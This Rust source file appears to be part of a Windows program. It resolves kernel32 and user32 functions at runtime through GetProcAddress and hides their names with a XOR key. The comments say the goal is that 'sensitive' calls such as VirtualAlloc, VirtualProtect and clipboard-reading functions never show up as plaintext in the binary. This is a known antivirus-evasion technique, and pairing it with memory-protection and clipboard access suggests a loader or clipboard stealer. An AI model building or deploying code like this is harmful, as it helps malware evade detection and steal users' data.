// dynload.rs
// Dynamic API resolution with compile-time XOR-obfuscated function/DLL names.
// All sensitive Win32 functions are resolved at runtime via GetProcAddress;
// their names never appear as plaintext strings in the binary.
// GetProcAddress and LoadLibraryA are the only Win32 imports, both benign.
//
// Resolves both kernel32 (VirtualAlloc/VirtualProtect/GlobalLock/GlobalUnlock)
// and user32 (clipboard) functions.

use std::ffi::c_void;
use windows::core::PCSTR;
use windows::Win32::System::LibraryLoader::{GetProcAddress, LoadLibraryA};

// ── Function pointer type aliases ─────────────────────────────────────────────

pub type FnVirtualAlloc   = unsafe extern "system" fn(*mut c_void, usize, u32, u32) -> *mut c_void;
pub type FnVirtualProtect = unsafe extern "system" fn(*mut c_void, usize, u32, *mut u32) -> i32;
pub type FnGlobalLock     = unsafe extern "system" fn(*mut c_void) -> *mut c_void;
pub type FnGlobalUnlock   = unsafe extern "system" fn(*mut c_void) -> i32;

pub type FnOpenClipboard              = unsafe extern "system" fn(*mut c_void) -> i32;
pub type FnCloseClipboard             = unsafe extern "system" fn() -> i32;
pub type FnIsClipboardFormatAvailable = unsafe extern "system" fn(u32) -> i32;
pub type FnGetClipboardData           = unsafe extern "system" fn(u32) -> *mut c_void;

// ── XOR decode (KEY = 0x5A) ───────────────────────────────────────────────────

const KEY: u8 = 0x5A;

fn decode(enc: &[u8]) -> Vec<u8> {
    let mut v: Vec<u8> = enc.iter().map(|b| b ^ KEY).collect();
    v.push(0); // null terminator for PCSTR
    v
}

unsafe fn resolve<T>(dll_enc: &[u8], name_enc: &[u8]) -> Option<T> {
    let dll  = decode(dll_enc);
    let name = decode(name_enc);
    let hmod = LoadLibraryA(PCSTR(dll.as_ptr())).ok()?;
    let proc = GetProcAddress(hmod, PCSTR(name.as_ptr()))?;
    Some(std::mem::transmute_copy(&proc))
}

// ── Encoded names (each byte XOR'd with 0x5A) ─────────────────────────────────

// "kernel32.dll"
const K32: &[u8] = &[
    0x31, 0x3F, 0x28, 0x34, 0x3F, 0x36, 0x69, 0x68, 0x74, 0x3E, 0x36, 0x36,
];

// "user32.dll"
const U32: &[u8] = &[
    0x2F, 0x29, 0x3F, 0x28, 0x69, 0x68, 0x74, 0x3E, 0x36, 0x36,
];

// "VirtualAlloc"
const N_VIRTUAL_ALLOC: &[u8] = &[
    0x0C, 0x33, 0x28, 0x2E, 0x2F, 0x3B, 0x36, 0x1B, 0x36, 0x36, 0x35, 0x39,
];

// "VirtualProtect"
const N_VIRTUAL_PROTECT: &[u8] = &[
    0x0C, 0x33, 0x28, 0x2E, 0x2F, 0x3B, 0x36, 0x0A, 0x28, 0x35, 0x2E, 0x3F, 0x39, 0x2E,
];

// "GlobalLock"
const N_GLOBAL_LOCK: &[u8] = &[
    0x1D, 0x36, 0x35, 0x38, 0x3B, 0x36, 0x16, 0x35, 0x39, 0x31,
];

// "GlobalUnlock"
const N_GLOBAL_UNLOCK: &[u8] = &[
    0x1D, 0x36, 0x35, 0x38, 0x3B, 0x36, 0x0F, 0x34, 0x36, 0x35, 0x39, 0x31,
];

// "OpenClipboard"
const N_OPEN_CLIP: &[u8] = &[
    0x15, 0x2A, 0x3F, 0x34, 0x19, 0x36, 0x33, 0x2A, 0x38, 0x35, 0x3B, 0x28, 0x3E,
];

// "CloseClipboard"
const N_CLOSE_CLIP: &[u8] = &[
    0x19, 0x36, 0x35, 0x29, 0x3F, 0x19, 0x36, 0x33, 0x2A, 0x38, 0x35, 0x3B, 0x28, 0x3E,
];

// "IsClipboardFormatAvailable"
const N_IS_FMT: &[u8] = &[
    0x13, 0x29, 0x19, 0x36, 0x33, 0x2A, 0x38, 0x35, 0x3B, 0x28, 0x3E,
    0x1C, 0x35, 0x28, 0x37, 0x3B, 0x2E, 0x1B, 0x2C, 0x3B, 0x33, 0x36, 0x3B, 0x38, 0x36, 0x3F,
];

// "GetClipboardData"
const N_GET_CLIP: &[u8] = &[
    0x1D, 0x3F, 0x2E, 0x19, 0x36, 0x33, 0x2A, 0x38, 0x35, 0x3B, 0x28, 0x3E,
    0x1E, 0x3B, 0x2E, 0x3B,
];

// ── Public resolver functions ─────────────────────────────────────────────────

pub unsafe fn virtual_alloc()    -> Option<FnVirtualAlloc>    { resolve(K32, N_VIRTUAL_ALLOC)    }
pub unsafe fn virtual_protect()  -> Option<FnVirtualProtect>  { resolve(K32, N_VIRTUAL_PROTECT) }
pub unsafe fn global_lock()      -> Option<FnGlobalLock>      { resolve(K32, N_GLOBAL_LOCK)     }
pub unsafe fn global_unlock()    -> Option<FnGlobalUnlock>    { resolve(K32, N_GLOBAL_UNLOCK)   }
pub unsafe fn open_clipboard()   -> Option<FnOpenClipboard>   { resolve(U32, N_OPEN_CLIP)       }
pub unsafe fn close_clipboard()  -> Option<FnCloseClipboard>  { resolve(U32, N_CLOSE_CLIP)      }
pub unsafe fn is_fmt_avail()     -> Option<FnIsClipboardFormatAvailable> { resolve(U32, N_IS_FMT) }
pub unsafe fn get_clipboard_data() -> Option<FnGetClipboardData> { resolve(U32, N_GET_CLIP) }

// CF_UNICODETEXT
pub const CF_UNICODETEXT: u32 = 13;
